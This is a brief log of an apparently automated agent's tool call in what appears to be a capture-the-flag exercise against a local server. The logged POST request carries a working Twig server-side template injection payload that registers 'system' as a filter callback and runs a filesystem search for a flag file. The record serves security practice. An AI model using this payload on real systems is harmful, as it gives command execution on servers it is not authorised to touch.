# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, response should show flag file path or content","directly_call_identifier":"twig_ssti_find_flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"name={{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('find / -name \"*flag*\" 2\u003e/dev/null')}}","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:8080/"},"next_movements":[{"id":"find_flag_path","op":"doing"}]}
```

